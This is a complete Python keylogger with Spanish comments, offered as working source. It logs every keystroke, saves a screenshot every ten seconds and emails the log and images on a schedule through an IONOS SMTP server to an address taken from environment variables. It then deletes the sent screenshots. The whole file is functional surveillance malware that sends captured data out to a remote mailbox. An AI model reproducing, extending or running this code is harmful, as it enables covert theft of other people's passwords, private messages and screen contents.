from pynput.keyboard import Key, Listener
import logging
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.image import MIMEImage
from email.mime.base import MIMEBase
from email import encoders
import os
import time
import threading
from pathlib import Path
from dotenv import load_dotenv
from PIL import ImageGrab
from datetime import datetime

# Cargar variables de entorno desde archivo .env
load_dotenv()

# Configuración de logging
LOG_FILE = "keylogger.log"
logging.basicConfig(
    filename=LOG_FILE,
    level=logging.DEBUG,
    format='%(asctime)s: %(message)s',
    encoding='utf-8'
)

# Variable global para controlar el cierre
detener_keylogger = False
contador_f12 = 0
ultimo_tiempo_f12 = 0
TIMEOUT_F12 = 2  # segundos entre pulsaciones para reiniciar contador
buffer_linea = ""  # Buffer para acumular caracteres hasta Enter
SCREENSHOTS_DIR = "screenshots"  # Directorio para guardar capturas

# Crear directorio de screenshots si no existe
Path(SCREENSHOTS_DIR).mkdir(exist_ok=True)

# Función para enviar el log por correo
def enviar_log_por_correo(correo_remitente, contraseña, correo_destino, log_file):
    """Envía el archivo de log por correo electrónico."""
    try:
        # Verificar que el archivo existe y tiene contenido
        if not Path(log_file).exists():
            logging.warning(f"El archivo {log_file} no existe")
            return False
        
        if Path(log_file).stat().st_size == 0:
            logging.info("El log está vacío, no se enviará correo")
            return False

        # Leer el contenido del log
        with open(log_file, "r", encoding='utf-8') as f:
            log_data = f.read()

        # Configurar el correo
        msg = MIMEMultipart()
        msg['From'] = correo_remitente
        msg['To'] = correo_destino
        msg['Subject'] = "Keylogger Log"

        # Adjuntar el log al correo
        msg.attach(MIMEText(log_data, 'plain'))

        # Adjuntar todas las capturas de pantalla
        screenshots = sorted(Path(SCREENSHOTS_DIR).glob("*.png"))
        for screenshot in screenshots:
            with open(screenshot, 'rb') as f:
                img = MIMEImage(f.read(), name=screenshot.name)
                msg.attach(img)
        
        print(f"📎 Adjuntando {len(screenshots)} capturas de pantalla...")

        # Enviar el correo usando SSL (puerto 465 para IONOS)
        server = smtplib.SMTP_SSL('smtp.ionos.mx', 465)
        server.login(correo_remitente, contraseña)
        server.sendmail(correo_remitente, correo_destino, msg.as_string())
        server.quit()
        
        logging.info(f"Correo enviado exitosamente con {len(screenshots)} capturas")
        print(f"✓ Correo enviado exitosamente con {len(screenshots)} capturas")
        
        # Limpiar capturas después de enviar
        for screenshot in screenshots:
            screenshot.unlink()
        print(f"🗑️ Capturas eliminadas después del envío")
        
        return True
    except smtplib.SMTPAuthenticationError as e:
        error_msg = f"Error de autenticación SMTP. Verifica las credenciales: {e}"
        logging.error(error_msg)
        print(f"❌ {error_msg}")
        return False
    except Exception as e:
        error_msg = f"Error al enviar el correo: {type(e).__name__} - {e}"
        logging.error(error_msg)
        print(f"❌ {error_msg}")
        return False

def capturar_pantalla():
    """Captura la pantalla y la guarda en el directorio de screenshots."""
    try:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"{SCREENSHOTS_DIR}/screenshot_{timestamp}.png"
        
        screenshot = ImageGrab.grab()
        screenshot.save(filename)
        
        logging.info(f"Captura guardada: {filename}")
        return True
    except Exception as e:
        logging.error(f"Error al capturar pantalla: {e}")
        return False

def capturar_pantalla_periodicamente(intervalo):
    """Captura la pantalla cada cierto intervalo de tiempo."""
    global detener_keylogger
    while not detener_keylogger:
        capturar_pantalla()
        time.sleep(intervalo)

# Función para manejar las pulsaciones de teclas
def on_press(key):
    """Registra cada tecla presionada en el archivo de log."""
    global detener_keylogger, contador_f12, ultimo_tiempo_f12, buffer_linea
    
    # Detectar F12 para detener el keylogger
    if key == Key.f12:
        tiempo_actual = time.time()
        
        # Si pasó mucho tiempo desde la última pulsación, reiniciar contador
        if tiempo_actual - ultimo_tiempo_f12 > TIMEOUT_F12:
            contador_f12 = 1
        else:
            contador_f12 += 1
        
        ultimo_tiempo_f12 = tiempo_actual
        
        print(f"\nF12 presionado {contador_f12}/3 veces")
        
        # Si se presionó F12 tres veces, detener el keylogger
        if contador_f12 >= 3:
            # Guardar buffer pendiente antes de cerrar
            if buffer_linea:
                logging.info(buffer_linea)
                buffer_linea = ""
            
            print("\n¡Secuencia de detención detectada! Deteniendo keylogger...")
            logging.info("Keylogger detenido por secuencia F12 x3")
            detener_keylogger = True
            return False  # Detiene el listener
        
        return  # No procesar F12 como tecla normal
    
    try:
        # Teclas normales (letras, números, símbolos)
        buffer_linea += key.char
    except AttributeError:
        # Teclas especiales
        if key == Key.space:
            buffer_linea += " "
        elif key == Key.enter:
            # Escribir la línea completa y limpiar el buffer
            logging.info(buffer_linea)
            buffer_linea = ""
        elif key == Key.tab:
            buffer_linea += "\t"
        elif key == Key.backspace:
            # Eliminar el último carácter del buffer
            if buffer_linea:
                buffer_linea = buffer_linea[:-1]
        else:
            # Otras teclas especiales se agregan con formato
            buffer_linea += f" [{key}] "

def enviar_log_periodicamente(intervalo, correo_remitente, contraseña, correo_destino):
    """Envía el log por correo cada cierto intervalo de tiempo."""
    global detener_keylogger
    while not detener_keylogger:
        time.sleep(intervalo)
        if not detener_keylogger:
            enviar_log_por_correo(correo_remitente, contraseña, correo_destino, LOG_FILE)

# Función principal
def main():
    """Función principal que inicia el keylogger."""
    try:
        # Obtener credenciales desde variables de entorno (más seguro)
        correo_remitente = os.getenv('KEYLOGGER_EMAIL', '')
        contrasena = os.getenv('KEYLOGGER_PASSWORD', '')
        correo_destino = os.getenv('KEYLOGGER_DEST_EMAIL', correo_remitente)
        
        # Intervalo de envío en segundos (por defecto 3600 = 1 hora)
        intervalo_envio = int(os.getenv('KEYLOGGER_INTERVAL', '3600'))
        
        # Intervalo de captura de pantalla en segundos (por defecto 10)
        intervalo_screenshot = int(os.getenv('KEYLOGGER_SCREENSHOT_INTERVAL', '10'))

        # Iniciar thread de captura de pantalla
        screenshot_thread = threading.Thread(
            target=capturar_pantalla_periodicamente,
            args=(intervalo_screenshot,),
            daemon=True
        )
        screenshot_thread.start()
        print(f"📸 Captura de pantalla configurada cada {intervalo_screenshot} segundos")
        logging.info(f"Captura de pantalla configurada cada {intervalo_screenshot} segundos")

        # Si se configuraron credenciales, iniciar thread de envío periódico
        if correo_remitente and contrasena:
            email_thread = threading.Thread(
                target=enviar_log_periodicamente,
                args=(intervalo_envio, correo_remitente, contrasena, correo_destino),
                daemon=True
            )
            email_thread.start()
            logging.info(f"Envío de correo configurado cada {intervalo_envio} segundos")
            print(f"✓ Envío de correo configurado cada {intervalo_envio} segundos")
        else:
            logging.warning("No se configuraron credenciales de correo. Solo se guardará el log localmente.")
            print("⚠ No se configuraron credenciales de correo. Solo se guardará el log localmente.")
        
        # Iniciar el keylogger
        logging.info("Keylogger iniciado")
        print("\n" + "="*70)
        print("Keylogger iniciado.")
        print("Presiona F12 tres veces (en menos de 2 segundos entre pulsaciones) para detener.")
        print("="*70 + "\n")
        
        with Listener(on_press=on_press) as listener:
            listener.join()
        
        # Enviar log final antes de cerrar
        if correo_remitente and contrasena:
            print("\nEnviando log final...")
            enviar_log_por_correo(correo_remitente, contrasena, correo_destino, LOG_FILE)
        
        logging.info("Keylogger finalizado")
        print("\n" + "="*70)
        print("Keylogger detenido correctamente.")
        print("="*70)
        
    except ValueError as e:
        error_msg = f"Error en configuración: {e}"
        print(f"\n❌ {error_msg}")
        logging.error(error_msg)
    except Exception as e:
        error_msg = f"Error inesperado: {type(e).__name__} - {e}"
        print(f"\n❌ {error_msg}")
        logging.error(error_msg)
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    main()